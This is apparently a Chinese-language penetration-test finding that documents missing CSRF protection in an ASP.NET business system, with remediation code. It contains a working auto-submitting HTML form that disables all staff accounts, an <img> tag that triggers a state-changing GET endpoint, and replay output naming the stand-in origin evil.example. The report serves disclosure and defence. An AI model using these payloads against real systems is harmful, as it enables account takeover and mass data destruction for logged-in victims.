# M-47 全站无 CSRF 防护：无 token、无 Origin/Referer 校验、Cookie 无 `SameSite`

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 7.1 — `AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`；无需账号，只需诱导受害者访问一个页面) |
| **漏洞类型** | CWE-352 跨站请求伪造 |
| **前置条件** | 受害者已登录本系统 + 访问攻击者页面（无需攻击者持有任何账号） |
| **影响** | 以受害者身份执行任意操作：删除客户、停用全员、改 admin 口令、批量转移客户 |
| **位置** | 全站；`Data.ashx` 唯一校验是"已登录"（`Data.cs:79`） |
| **PCAP** | `pcap/M47-no-csrf-protection.pcapng`（3.1 KB） |
| **执行日志** | `pcap/M47-no-csrf-protection.log` |
| **重放脚本** | `probe_M47.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 现状

```
grep -rc 'ValidateAntiForgeryToken|AddAntiforgery' src*/  →  0 处
```

`Data.ashx` 的分发入口（`Data.cs:75-80`）：

```csharp
string FormName = HttpContext.Request.Form.TryGetValue("FormName", ...);
string Command  = HttpContext.Request.Form.TryGetValue("Command", ...);
string Data     = HttpContext.Request.Form.TryGetValue("Data", ...);

if (!string.IsNullOrWhiteSpace(await sc.Get_UserName()))     // ← 唯一校验：已登录
{
    switch (FormName) { ... }
}
```

**不看 `Origin`、不看 `Referer`、不看 `Content-Type`、不要求任何自定义头或 token。**

`userToken` Cookie 也没有 `SameSite`（见 M-45），浏览器按默认 `Lax` 处理。

## 2. 实测

### 2.1 跨站请求被完全接受

```
带 Origin: http://evil.example  +  Referer: http://evil.example/attack.html
→ http=200，正常处理
```

### 2.2 跨站形态执行危险操作

```
before: [('C1','客户A', Del=0)]
跨站 POST FormName=Client&Command=Delete&Data={"Data":{}}
→ http=200
after : [('C1','客户A', Del=1)]          ← 客户被软删除
```

请求头里明确写着 `Origin: http://evil.example`，服务端完全无视。

## 3. 攻击页面（无需任何凭据）

```html
<form id=f action="http://127.0.0.1:8088/AJAX/Data.ashx" method=POST>
  <input name=FormName value="Staff">
  <input name=Command  value="Stop">
  <input name=Data     value='{"Data":{"UserName":"attacker"}}'>
</form>
<script>document.getElementById('f').submit()</script>
```

受害者访问这个页面，浏览器自动提交表单并带上 `userToken`，服务端执行 `Staff/Stop`。

**与 M-32 组合的后果**：`Staff/Stop` 在省略 `Search` 时作用于**全表**——受害者（哪怕是普通员工）访问一次页面，就导致除 `admin` 外全公司账号被停用、全公司客户归属被改成 `attacker`。

## 4. 进一步的放大器：`GET` 也能触发

`Down.aspx` 与 `API/Service/Service.aspx` 都是 `[HttpGet]`：

```csharp
[Route("API/Service/Service.aspx")]
public async Task<IActionResult> API()
{
    if (Request.Query["Cate"].ToString() == "FormRemind_Push")
    {
        FormRemind_Push();                  // ← 修改数据库：改提醒时间、清过期会话
    }
    return Content("OK");
}
```

`<img src="http://127.0.0.1:8088/API/Service/Service.aspx?Cate=FormRemind_Push">` 一行就能触发（M-22 已记录该入口未授权，本条补充它的 CSRF 属性）。

## 5. 为什么 `SameSite` 的缺失让这条更严重

现代浏览器默认 `SameSite=Lax`，它对**跨站 POST** 通常不发送 Cookie——这本来会救下大部分场景。但：

1. 本系统未显式声明，行为依赖浏览器版本与默认值（旧版浏览器/WebView 默认 `None`）；
2. `Lax` **允许顶级导航的 GET 请求携带 Cookie**——`<a href="...">` 或 `window.location=` 触发的 GET 会带上，正好命中了 `Down.aspx` / `API/Service` 这类 GET 入口；
3. 若部署时被反向代理改写了 Cookie 属性，或不设置 `SameSite` 时某些客户端默认 `None`，POST 也会携带。

**所以不能依赖浏览器的默认 `Lax` 作为防护。**

## 6. 危害清单（以受害者身份）

| 操作 | 单次误访的后果 |
|---|---|
| `Staff/Stop`（省 `Search`） | 除 admin 外全员停用 + 全公司客户易主（M-32） |
| `Staff/Update` | 改 admin 口令（H-11）→ 持久接管 |
| `Client/Delete`（省 `Search`） | 全公司客户软删 |
| `System_Product/Delete` | 产品目录清空（M-9） |
| `Client/Transfer` | 批量转移客户 |
| `API/Service/Service.aspx?Cate=FormRemind_Push` | 状态篡改（GET，最简单） |

**这些操作全部只需一个 `<form>` 或一个 `<img>`。**

## 7. 为什么容易漏

- CSRF 在技术扫描器里通常报"Low"（因为没有直接的数据泄露），但它在本系统里**危害极高**，因为所有敏感操作都是"单次 POST、无二次确认、无频率限制、无审计价值（M-36 可伪造日志）"；
- 前端是 SPA，所有请求都用 `fetch` 带自定义头——**开发时可能觉得"JSON 请求天然防 CSRF"**（因为跨站 `fetch` 会被 CORS 拦）。但这里用的是 `application/x-www-form-urlencoded`（`--data-urlencode`），**属于"简单请求"，不触发预检**，所以跨站表单可以直接提交；
- 系统有 Session Cookie 与 UA 绑定（`HR_A_Cache` 的 `UA` 列）——这可能让开发认为"跨站请求的 UA 不同所以会失败"。但 CSR​F 场景下攻击者用的是**受害者自己的浏览器**，UA 完全一致。

## 8. 修复

### 8.1 最低成本：校验 `Origin` / `Referer`

```csharp
// Data.ashx 入口，第一件事
var origin = Request.Headers.Origin.FirstOrDefault();
var referer = Request.Headers.Referer.FirstOrDefault();
string host = Request.Host.Value;
if (origin != null && !origin.Contains(host)) { Log("CSRF: bad origin"); return ""; }
if (origin == null && referer != null && !referer.Contains(host)) { Log("CSRF: bad referer"); return ""; }
```

### 8.2 推荐：加自定义头校验

SPA 用 `fetch` 时可以带 `X-Requested-With: XMLHttpRequest`，跨站表单无法设置自定义头：

```csharp
if (Request.Headers["X-Requested-With"] != "XMLHttpRequest") return "";
```

这一条能挡住**全部**基于表单的 CSRF，且零成本（前端本来就用 `fetch`）。

### 8.3 完整方案：CSRF token + SameSite

```csharp
// Program.cs
builder.Services.AddAntiforgery(o => o.HeaderName = "X-CSRF-TOKEN");
// Cookie
Response.Cookies.Append("userToken", token, new CookieOptions {
    HttpOnly = true, Secure = true, SameSite = SameSiteMode.Strict
});
```

要点：

1. **`SameSite=Strict` 对这套系统是安全的**——没有第三方站点需要跳转进来；
2. **GET 入口（`Down.aspx`、`API/Service`）必须改为 POST 或加 token**，因为 `<img>`/`<a>` 无法拦截；
3. **`Data.ashx` 应当拒绝 `application/x-www-form-urlencoded`**，只接受 `application/json` + 自定义头——这一条同时解决了 CSRF 与"简单请求绕过 CORS 预检"两个问题。

## 9. 与报告其他条目的关系

| 条目 | 关系 |
|---|---|
| M-32 | CSRF 的高危载荷来源（一条请求瘫痪全公司） |
| H-11 | CSRF 可直接改 admin 口令 → 持久接管 |
| M-22 | `FormRemind_Push` 是 GET 入口，`<img>` 即可触发 |
| M-45 | Cookie 无 `SameSite` 使 CSRF 不受浏览器默认策略保护 |
| M-46 | 无 CSP，攻击者页面可自由构造 |

**本条的独特之处：它是唯一一条"攻击者不需要任何账号"的、可造成大规模破坏的路径。** 前面所有条目都要求"任意已登录账号"，而 CSRF 只要求"受害者登录过"。
